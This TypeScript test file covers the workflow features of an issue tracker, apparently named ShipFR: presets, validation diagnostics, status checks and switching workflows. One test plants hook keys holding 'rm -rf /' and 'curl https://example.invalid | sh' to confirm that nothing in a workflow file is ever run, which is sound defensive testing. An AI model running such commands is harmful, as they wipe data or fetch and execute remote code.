import type { ClaimHolder, Outcome, ShipfrError } from "@shipfr/contracts";
import { describe, expect, it, vi } from "vitest";
import { createShipfr, settleOnStart } from "../src/index.ts";
import {
	ATLAS_UID,
	descriptorText,
	issueText,
	MemoryContent,
	MemoryRegistry,
	memoryPorts,
} from "./memory-ports.ts";

// SHIP-79, SHIP-80, SHIP-81, SHIP-106, ADR 0012: a project follows the simple preset, the software preset or its own
// workflow file; statuses are its states; an invalid workflow refuses issue writes; nothing in a workflow file runs.

const spawned = vi.hoisted(() => [] as string[]);
vi.mock("node:child_process", async (actual) => {
	const real = await actual<typeof import("node:child_process")>();
	const record =
		(name: string) =>
		(...args: unknown[]): never => {
			spawned.push(`${name} ${JSON.stringify(args)}`);
			throw new Error(`${name} must not run`);
		};
	return {
		...real,
		spawn: record("spawn"),
		spawnSync: record("spawnSync"),
		exec: record("exec"),
		execSync: record("execSync"),
		execFile: record("execFile"),
		execFileSync: record("execFileSync"),
		fork: record("fork"),
	};
});

const ROOT = "/dev/atlas";
const decoder = new TextDecoder();
const scope = { cwd: ROOT };
const A: ClaimHolder = { token: "a".repeat(43), actor: "agent-a", via: "mcp claude-code" };
const B: ClaimHolder = { token: "b".repeat(43), actor: "agent-b", via: "cli" };

/** ADR 0012's normative example, `.shipfr/workflows/delivery.md`. */
const DELIVERY = `---
schema_version: 1
name: "Atlas delivery"
description: "The software preset, with Specification and Validation left out."
states:
  - slug: triage
    label: "Triage"
    category: backlog
    next: [ready, canceled]
  - slug: ready
    label: "Ready"
    category: unstarted
    next: [in_progress, triage, canceled]
  - slug: in_progress
    label: "In Progress"
    category: started
    next: [review, ready, canceled]
    requires: [claim, prerequisites]
  - slug: review
    label: "Review"
    category: review
    next: [done, in_progress, canceled]
    requires: [acceptance_criteria, definition_of_done]
  - slug: done
    label: "Done"
    category: done
    next: [ready]
  - slug: canceled
    label: "Canceled"
    category: canceled
    next: [triage]
definition_of_done:
  - "Tests cover the change"
  - "The docs the change affects are updated"
---

Atlas is small enough to review and validate in one step. This text is for people: ShipFR shows it with the workflow and never parses it.
`;

function atlas({
	workflow,
	files = {},
	issues = { "ATL-1-one.md": issueText(1), "ATL-2-two.md": issueText(2, { status: "done" }) },
}: {
	workflow?: string;
	files?: Record<string, string>;
	issues?: Record<string, string>;
} = {}) {
	const content = new MemoryContent().descriptor(
		ROOT,
		descriptorText(
			ATLAS_UID,
			"ATL",
			"Atlas",
			workflow === undefined ? [] : [`workflow: ${workflow}`],
		),
	);
	for (const [name, text] of Object.entries(issues)) content.issue(ROOT, name, text);
	for (const [name, text] of Object.entries(files)) content.workflow(ROOT, name, text);
	const ports = memoryPorts(
		content,
		new MemoryRegistry().with({ uid: ATLAS_UID, path: ROOT, added_at: "2026-11-01T09:00:00Z" }),
	);
	return {
		ports,
		content,
		api: createShipfr(ports),
		descriptor: (): string => decoder.decode(content.descriptors.get(ROOT)),
		issue: (name: string): string => decoder.decode(content.issueBytes(ROOT, name)),
	};
}

function value<T>(outcome: Outcome<T>): T {
	if (!outcome.ok) throw new Error(JSON.stringify(outcome.error));
	return outcome.value;
}

function error<T>(outcome: Outcome<T>): ShipfrError {
	if (outcome.ok) throw new Error(`expected an error, got ${JSON.stringify(outcome.value)}`);
	return outcome.error;
}

describe("workflow show", () => {
	it("gives a project without a workflow key the simple preset", async () => {
		const shown = value(await atlas().api.showWorkflow({ scope }));
		expect(shown).toMatchObject({
			workflow: null,
			source: "preset",
			file: null,
			revision: null,
			valid: true,
			name: "Simple",
			definition_of_done: [],
			diagnostics: [],
		});
		expect(shown.descriptor_revision).toMatch(/^sha256:/);
		expect(shown.states.map((s) => [s.slug, s.label, s.category, s.order, s.next])).toStrictEqual([
			["todo", "To Do", "unstarted", 1, "any"],
			["in_progress", "In Progress", "started", 2, "any"],
			["review", "Review", "review", 3, "any"],
			["done", "Done", "done", 4, "any"],
			["canceled", "Canceled", "canceled", 5, "any"],
		]);
	});

	it("reads the software preset by name", async () => {
		const shown = value(await atlas({ workflow: "software" }).api.showWorkflow({ scope }));
		expect(shown.source).toBe("preset");
		expect(shown.states.map((s) => s.slug)).toStrictEqual([
			"triage",
			"specification",
			"ready",
			"in_progress",
			"review",
			"validation",
			"done",
			"canceled",
		]);
		expect(shown.states[3]).toStrictEqual({
			slug: "in_progress",
			label: "In Progress",
			category: "started",
			order: 4,
			next: ["review", "ready", "canceled"],
			requires: ["claim", "prerequisites"],
		});
	});

	it("reads ADR 0012's delivery.md with its states, Definition of Done and revision", async () => {
		const t = atlas({ workflow: "delivery.md", files: { "delivery.md": DELIVERY } });
		const shown = value(await t.api.showWorkflow({ scope }));
		expect(shown).toMatchObject({
			workflow: "delivery.md",
			source: "file",
			file: ".shipfr/workflows/delivery.md",
			valid: true,
			name: "Atlas delivery",
			description: "The software preset, with Specification and Validation left out.",
			definition_of_done: ["Tests cover the change", "The docs the change affects are updated"],
			diagnostics: [],
		});
		expect(shown.revision).toMatch(/^sha256:[0-9a-f]{64}$/);
		expect(shown.body).toContain("ShipFR shows it with the workflow and never parses it.");
		expect(shown.states.map((s) => [s.slug, s.order, s.requires])).toStrictEqual([
			["triage", 1, []],
			["ready", 2, []],
			["in_progress", 3, ["claim", "prerequisites"]],
			["review", 4, ["acceptance_criteria", "definition_of_done"]],
			["done", 5, []],
			["canceled", 6, []],
		]);
	});

	it("shows an invalid workflow with why, rather than refusing", async () => {
		const shown = value(await atlas({ workflow: "missing.md" }).api.showWorkflow({ scope }));
		expect(shown).toMatchObject({ valid: false, source: "file", states: [], name: null });
		expect(shown.diagnostics.map((d) => [d.code, d.severity])).toStrictEqual([
			["workflow.invalid", "error"],
		]);
		expect(shown.diagnostics[0]?.message).toContain(
			".shipfr/workflows/missing.md, which doesn't exist",
		);
	});
});

describe("workflow validate", () => {
	const bad = (text: string) =>
		atlas({ workflow: "bad.md", files: { "bad.md": text } }).api.validateWorkflow({ scope });
	const file = (states: string, top = "") =>
		`---\nschema_version: 1\nname: "Bad"\n${top}states:\n${states}---\n`;

	it("reports each rule break with ADR 0001's codes, naming the state", async () => {
		const refused = error(
			await bad(
				file(
					[
						"  - slug: todo",
						'    label: "To Do"',
						"    category: unstarted",
						"    next: [doing]",
						"  - slug: todo",
						'    label: "to do"',
						"    category: someday",
						"    next: any",
						"    requires: [claim, claim, review]",
						"  - label: Missing slug",
						"    category: started",
						"    next: 3",
						"",
					].join("\n"),
				),
			),
		);
		expect(refused.code).toBe("workflow.invalid");
		const diagnostics = refused.details?.diagnostics as { code: string; message: string }[];
		expect(diagnostics.map((d) => [d.code, d.message])).toStrictEqual([
			["workflow.invalid", expect.stringContaining(".shipfr/workflows/bad.md has errors")],
			[
				"validation.bad_value",
				"State 1 (`todo`): `next` names `doing`, which is not a state of this workflow.",
			],
			["validation.bad_value", "State 2 (`todo`): the slug `todo` is already used by state 1."],
			[
				"validation.bad_value",
				'State 2 (`todo`): the label "to do" is already used by state 1 (labels are compared ignoring case).',
			],
			[
				"validation.bad_value",
				'State 2 (`todo`): `category` must be one of backlog, unstarted, started, review, done, canceled; found "someday".',
			],
			["validation.bad_value", "State 2 (`todo`): `requires` lists `claim` twice."],
			[
				"validation.bad_value",
				"State 2 (`todo`): `requires` names `review`, which is not a gate: use claim, prerequisites, acceptance_criteria, definition_of_done, plan_approval, evidence, observed_evidence.",
			],
			["validation.missing_key", "State 3: `slug` is required."],
			["validation.wrong_type", "State 3: `next` must be `any` or a list of state slugs; found 3."],
			[
				"validation.bad_value",
				"`states` must have at least one state in the `done` category, so ShipFR can tell when a prerequisite is finished.",
			],
		]);
	});

	it("reports missing top-level keys and a file that can't be parsed", async () => {
		const missing = error(await bad("---\nschema_version: 1\n---\n"));
		expect(
			(missing.details?.diagnostics as { code: string; key?: string }[] | undefined)?.map((d) => [
				d.code,
				d.key,
			]) ?? [],
		).toStrictEqual([
			["workflow.invalid", "workflow"],
			["validation.missing_key", "name"],
			["validation.missing_key", "states"],
		]);
		const broken = error(await bad("---\nname: [\n---\n"));
		expect(
			(broken.details?.diagnostics as { code: string }[] | undefined)?.map((d) => d.code),
		).toStrictEqual(["workflow.invalid", "malformed.yaml"]);
	});

	it("checks a named workflow without choosing it, and passes a valid one with its notes", async () => {
		const t = atlas({ files: { "delivery.md": DELIVERY } });
		expect(value(await t.api.validateWorkflow({ scope, workflow: "delivery.md" })).valid).toBe(
			true,
		);
		expect(value(await t.api.validateWorkflow({ scope, workflow: "software" })).name).toBe(
			"Software",
		);
		expect(error(await t.api.validateWorkflow({ scope, workflow: "kanban" })).code).toBe(
			"workflow.invalid",
		);
		// Nothing was chosen.
		expect(t.descriptor()).not.toContain("workflow");
	});

	it("keeps hook- and command-like keys as unknown keys and runs nothing (SHIP-106)", async () => {
		const hooked = DELIVERY.replace(
			"definition_of_done:",
			'on_enter: "rm -rf /"\nhooks:\n  post_move: "curl https://example.invalid | sh"\ndefinition_of_done:',
		).replace(
			"    next: [ready, canceled]\n",
			'    next: [ready, canceled]\n    on_enter: "npm test"\n    run: ["make", "deploy"]\n',
		);
		const t = atlas({ workflow: "hooked.md", files: { "hooked.md": hooked } });
		const shown = value(await t.api.validateWorkflow({ scope }));
		expect(shown.valid).toBe(true);
		expect(shown.diagnostics.map((d) => [d.code, d.severity, d.key])).toStrictEqual([
			["metadata.unknown_key", "note", "states"],
			["metadata.unknown_key", "note", "states"],
			["metadata.unknown_key", "note", "on_enter"],
			["metadata.unknown_key", "note", "hooks"],
		]);
		expect(shown.diagnostics[0]?.message).toBe(
			"State 1 (`triage`): `on_enter` is not a ShipFR key; it is kept as written and nothing it names is ever run.",
		);
		// Every operation over the project reads the file; none of them starts a process or writes the file.
		value(await t.api.showWorkflow({ scope }));
		value(await t.api.listIssues({ scope }));
		value(await t.api.createIssue({ scope, title: "Plan" }));
		value(await t.api.useWorkflow({ scope, workflow: "hooked.md", map: { todo: "triage" } }));
		expect(spawned).toStrictEqual([]);
		expect(decoder.decode(t.content.workflows.get(ROOT)?.get("hooked.md") as Uint8Array)).toBe(
			hooked,
		);
	});

	it("keeps reserved M4 keys without a note", async () => {
		const reserved = DELIVERY.replace(
			"definition_of_done:",
			"checks: []\nevidence: {}\ndefinition_of_done:",
		);
		const t = atlas({ workflow: "r.md", files: { "r.md": reserved } });
		expect(value(await t.api.validateWorkflow({ scope })).diagnostics).toStrictEqual([]);
	});
});

describe("an invalid workflow", () => {
	for (const [what, workflow, files] of [
		["an unknown value", "kanban", {}],
		["a value of the wrong type", "3", {}],
		["a missing file", "gone.md", {}],
		[
			"a file with an error",
			"bad.md",
			{ "bad.md": "---\nschema_version: 1\nname: Bad\nstates: []\n---\n" },
		],
	] as const) {
		it(`refuses issue writes for ${what}, but not reads or descriptor writes`, async () => {
			const t = atlas({ workflow, files });
			const before = t.issue("ATL-1-one.md");
			const edit = error(await t.api.editIssue({ scope, ref: "ATL-1", title: "New" }));
			expect(edit.code).toBe("workflow.invalid");
			expect(edit.details?.diagnostics).toEqual(
				expect.arrayContaining([expect.objectContaining({ code: "workflow.invalid" })]),
			);
			expect(error(await t.api.createIssue({ scope, title: "New" })).code).toBe("workflow.invalid");
			expect(t.issue("ATL-1-one.md")).toBe(before);
			expect(t.content.issueCreates).toStrictEqual([]);

			// Reads still work, the statuses checked for their form only.
			const listed = value(await t.api.listIssues({ scope }));
			expect(listed.states).toStrictEqual([]);
			expect(listed.issues.map((i) => [i.status, i.valid])).toStrictEqual([
				["todo", true],
				["done", true],
			]);
			expect(value(await t.api.listIssues({ scope, status: ["done"] })).issues).toHaveLength(1);
			expect(value(await t.api.showIssue({ scope, ref: "ATL-1" })).issue.valid).toBe(true);
			// The descriptor stays valid and writable, so ShipFR itself can repair the project.
			expect(value(await t.api.showProject(scope)).state).toBe("ok");
			const repaired = value(await t.api.useWorkflow({ scope, workflow: "simple" }));
			expect(repaired.change).toBe("switched");
			expect(value(await t.api.editIssue({ scope, ref: "ATL-1", title: "New" })).change).toBe(
				"replaced",
			);
		});
	}
});

describe("statuses are the workflow's states", () => {
	it("accepts canceled in a project without a workflow key, and starts new issues in todo", async () => {
		const t = atlas();
		const edited = value(await t.api.editIssue({ scope, ref: "ATL-1", status: "Canceled" }));
		expect(edited.changes).toStrictEqual([
			{ field: "status", previous: "todo", value: "canceled" },
		]);
		const created = value(await t.api.createIssue({ scope, title: "New" }));
		expect(created.issue.status).toBe("todo");
	});

	it("checks create, edit and list against a software project's states, listing them", async () => {
		const t = atlas({
			workflow: "software",
			issues: { "ATL-1-one.md": issueText(1, { status: "triage" }) },
		});
		const created = value(await t.api.createIssue({ scope, title: "Plan the trip" }));
		expect(created.issue.status).toBe("triage");
		const file = t.content.issueCreates[0]?.file;
		expect(
			file !== undefined && "fields" in file
				? file.fields.find((f) => f.key === "status")?.value
				: undefined,
		).toBe("triage");
		const refused = error(await t.api.editIssue({ scope, ref: "ATL-1", status: "todo" }));
		expect(refused.code).toBe("invalid_input");
		expect(refused.message).toBe(
			'"todo" is not a status. Use one of triage, specification, ready, in_progress, review, validation, done, canceled (or Triage, Specification, Ready, In Progress, Review, Validation, Done, Canceled).',
		);
		expect(refused.details?.states).toHaveLength(8);
		expect(error(await t.api.createIssue({ scope, title: "X", status: "todo" })).code).toBe(
			"invalid_input",
		);
		expect(error(await t.api.listIssues({ scope, status: ["todo"] })).code).toBe("invalid_input");
		expect(
			value(await t.api.editIssue({ scope, ref: "ATL-1", status: "Specification" })).changes,
		).toStrictEqual([{ field: "status", previous: "triage", value: "specification" }]);
		const listed = value(await t.api.listIssues({ scope, status: ["specification,Triage"] }));
		expect(listed.status_filter).toStrictEqual(["triage", "specification"]);
		expect(listed.states.map((s) => s.label)).toContain("Validation");
		expect(value(await t.api.showIssue({ scope, ref: "ATL-1" })).states).toHaveLength(8);
	});

	it("marks an issue whose status isn't a state invalid, listing the states, and won't write it", async () => {
		const t = atlas({ workflow: "delivery.md", files: { "delivery.md": DELIVERY } });
		const shown = value(await t.api.showIssue({ scope, ref: "ATL-1" })).issue;
		expect(shown.valid).toBe(false);
		expect(shown.status).toBeNull();
		expect(shown.diagnostics[0]).toMatchObject({
			code: "validation.bad_value",
			key: "status",
			message:
				'`status` must be one of triage, ready, in_progress, review, done, canceled; found "todo".',
		});
		expect(error(await t.api.editIssue({ scope, ref: "ATL-1", title: "X" })).code).toBe(
			"validation.failed",
		);
	});

	it("starts a new issue in a workflow file's first state", async () => {
		const t = atlas({ workflow: "delivery.md", files: { "delivery.md": DELIVERY }, issues: {} });
		expect(value(await t.api.createIssue({ scope, title: "One" })).issue.status).toBe("triage");
	});
});

describe("workflow use", () => {
	it("inserts only the workflow line before the closing ---, journaled, with an event", async () => {
		const t = atlas({ issues: { "ATL-1-one.md": issueText(1, { status: "done" }) } });
		const before = t.descriptor();
		const used = value(await t.api.useWorkflow({ scope, workflow: "software" }));
		expect(used).toMatchObject({ change: "switched", previous: null, moved: [] });
		expect(used.workflow.name).toBe("Software");
		expect(used.workflow.descriptor_revision).toBe(used.revision);
		expect(t.descriptor()).toBe(
			before.replace('name: "Atlas"\n', 'name: "Atlas"\nworkflow: software\n'),
		);
		expect(t.content.descriptorFieldWrites.map((w) => w.locked)).toStrictEqual([true]);
		expect(t.content.plans.map((p) => [p.file, p.edited])).toStrictEqual([
			["project.md", ["workflow"]],
		]);
		expect(t.ports.runtime.writes.size).toBe(0);
		expect(
			t.ports.events.changes.map((e) => [e.kind, "fields" in e ? e.fields : null]),
		).toStrictEqual([["project.edited", ["workflow"]]]);
	});

	it("replaces an existing value in place, and repeats as unchanged", async () => {
		const t = atlas({ workflow: "software", issues: {} });
		const before = t.descriptor();
		value(await t.api.useWorkflow({ scope, workflow: "simple" }));
		expect(t.descriptor()).toBe(before.replace("workflow: software", "workflow: simple"));
		const again = value(await t.api.useWorkflow({ scope, workflow: "simple" }));
		expect(again.change).toBe("unchanged");
		expect(t.content.descriptorFieldWrites).toHaveLength(1);
	});

	it("replaces a workflow written as a list or a mapping with the one value (SHIP-272)", async () => {
		for (const written of [
			"\n  - simple\n  - software",
			"\n  name: delivery\n  file: delivery.md",
		]) {
			const t = atlas({ workflow: written, issues: {} });
			const before = t.descriptor();
			expect(value(await t.api.showWorkflow({ scope })).valid).toBe(false);
			const used = value(await t.api.useWorkflow({ scope, workflow: "software" }));
			expect(used).toMatchObject({ change: "switched", previous: null });
			expect(t.descriptor()).toBe(before.replace(`workflow: ${written}`, "workflow: software"));
			expect(value(await t.api.showWorkflow({ scope })).name).toBe("Software");
		}
	});

	it("refuses a list or mapping it can't replace, saying exactly what to edit by hand (SHIP-272)", async () => {
		const t = atlas({
			workflow: "\n  name: delivery\n  states:\n    - todo",
			issues: { "ATL-1-one.md": issueText(1) },
		});
		const before = t.descriptor();
		const line = before.split("\n").indexOf("workflow: ") + 1;
		const refused = error(
			await t.api.useWorkflow({ scope, workflow: "software", map: { todo: "ready" } }),
		);
		expect(refused.code).toBe("edit.refused");
		expect(refused.message).toBe(
			"`workflow` in .shipfr/project.md of ATL is written in a way ShipFR can't change by replacing one value, so it was not edited. The issue --map named was moved.",
		);
		expect(refused.hint).toBe(
			`In .shipfr/project.md, replace \`workflow:\` on line ${line} and every line indented under it with the one line \`workflow: software\`; no issue needs to move.`,
		);
		expect(refused.details).toMatchObject({ file: ".shipfr/project.md", line });
		expect(t.descriptor()).toBe(before);
	});

	it("keeps a settled rename's waiting warning when the switch fails after moving an issue (SHIP-336)", async () => {
		const t = atlas({
			workflow: "\n  name: delivery\n  states:\n    - todo",
			issues: { "ATL-1-one.md": issueText(1) },
		});
		const warning = {
			code: "document.rename_incomplete",
			severity: "warning",
			message: "docs/spec.md still links docs/a.md.",
		} as const;
		t.ports.runtime.interrupted({
			projectUid: ATLAS_UID,
			operation: "doc.rename",
			key: null,
			issueUid: null,
			issueId: null,
			file: "docs/a.md",
			expectedRevision: null,
			newRevision: "",
			temps: [],
			planned: { to: "docs/b.md", warnings: [warning] },
			startedAt: "2026-12-07T10:00:00.000Z",
		});
		const waiting = () =>
			[...t.ports.runtime.writes.values()].filter((entry) => entry.operation === "doc.rename");
		// The issue's move is a write inside the switch: the switch, which fails, is the one that would tell it.
		const refused = error(
			await t.api.useWorkflow({ scope, workflow: "software", map: { todo: "ready" } }),
		);
		expect(refused.code).toBe("edit.refused");
		expect(t.issue("ATL-1-one.md")).toContain("status: ready");
		expect(waiting()).toHaveLength(1);
		// Issue writes are refused while the workflow is a mapping: the service's start tells it instead.
		expect(await settleOnStart(t.ports)).toMatchObject([
			{ kind: "settled", warnings: [warning.message] },
		]);
		expect(waiting()).toStrictEqual([]);
	});

	it("refuses while issues have statuses the new workflow lacks, listing them, and writes nothing", async () => {
		const t = atlas();
		const before = t.descriptor();
		const refused = error(await t.api.useWorkflow({ scope, workflow: "software" }));
		expect(refused.code).toBe("workflow.unmapped_status");
		expect(refused.message).toBe(
			"1 issue has a status that Software doesn't have (todo), so ATL keeps simple. Nothing was written.",
		);
		expect(refused.hint).toContain("--map todo=<state>");
		expect(refused.details?.issues).toStrictEqual([
			{
				uid: "019b3fa1-2ce8-7000-8000-000000000001",
				id: "ATL-1",
				title: "Issue 1",
				status: "todo",
				file: ".shipfr/issues/ATL-1-one.md",
			},
		]);
		expect(t.descriptor()).toBe(before);
	});

	it("with --map moves those issues' status lines first, then the descriptor", async () => {
		const t = atlas();
		const before = t.issue("ATL-1-one.md");
		const used = value(
			await t.api.useWorkflow({ scope, workflow: "software", map: { todo: "Ready" } }),
		);
		expect(used.moved).toMatchObject([{ id: "ATL-1", from: "todo", to: "ready" }]);
		expect(t.issue("ATL-1-one.md")).toBe(before.replace("status: todo", "status: ready"));
		expect(t.content.plans.map((p) => p.file)).toStrictEqual(["ATL-1-one.md", "project.md"]);
		expect(
			value(await t.api.listIssues({ scope })).issues.map((i) => [i.id, i.status, i.valid]),
		).toStrictEqual([
			["ATL-1", "ready", true],
			["ATL-2", "done", true],
		]);
		expect(t.ports.events.changes.map((e) => e.kind)).toStrictEqual([
			"issue.edited",
			"project.edited",
		]);
	});

	it("refuses a map to a state the new workflow lacks", async () => {
		const refused = error(
			await atlas().api.useWorkflow({ scope, workflow: "software", map: { todo: "someday" } }),
		);
		expect(refused.code).toBe("invalid_input");
		expect(refused.message).toContain('--map todo=someday: "someday" is not a state of Software.');
	});

	it("refuses an invalid target, keeping the descriptor", async () => {
		const t = atlas({ files: { "bad.md": "---\nschema_version: 1\n---\n" } });
		const before = t.descriptor();
		const refused = error(await t.api.useWorkflow({ scope, workflow: "bad.md" }));
		expect(refused.code).toBe("workflow.invalid");
		expect(error(await t.api.useWorkflow({ scope, workflow: "kanban" })).code).toBe(
			"workflow.invalid",
		);
		expect(error(await t.api.useWorkflow({ scope, workflow: " simple" })).code).toBe(
			"invalid_input",
		);
		expect(t.descriptor()).toBe(before);
	});

	it("checks the expected revision and answers a repeated key with the first result", async () => {
		const t = atlas({ issues: {} });
		const stale = error(
			await t.api.useWorkflow({
				scope,
				workflow: "software",
				expected_revision: `sha256:${"0".repeat(64)}`,
			}),
		);
		expect(stale.code).toBe("conflict.stale_revision");
		const first = value(
			await t.api.useWorkflow({ scope, workflow: "software", idempotency_key: "k-1" }),
		);
		value(await t.api.useWorkflow({ scope, workflow: "simple" }));
		const replay = await t.api.useWorkflow({ scope, workflow: "software", idempotency_key: "k-1" });
		expect(replay.ok && replay.value).toStrictEqual(first);
		expect(replay.ok && replay.warnings.map((w) => w.code)).toStrictEqual(["idempotency.replayed"]);
		expect(t.descriptor()).toContain("workflow: simple");
	});

	it("won't move an issue someone else has claimed, writing nothing", async () => {
		const t = atlas();
		value(await t.api.claimIssue({ scope, ref: "ATL-1", holder: A }));
		const before = t.descriptor();
		const refused = error(
			await t.api.useWorkflow({ scope, workflow: "software", map: { todo: "ready" }, holder: B }),
		);
		expect(refused.code).toBe("conflict.claim_held");
		expect(t.descriptor()).toBe(before);
		expect(t.issue("ATL-1-one.md")).toContain("status: todo");
		value(
			await t.api.useWorkflow({ scope, workflow: "software", map: { todo: "ready" }, holder: A }),
		);
		expect(t.issue("ATL-1-one.md")).toContain("status: ready");
	});
});
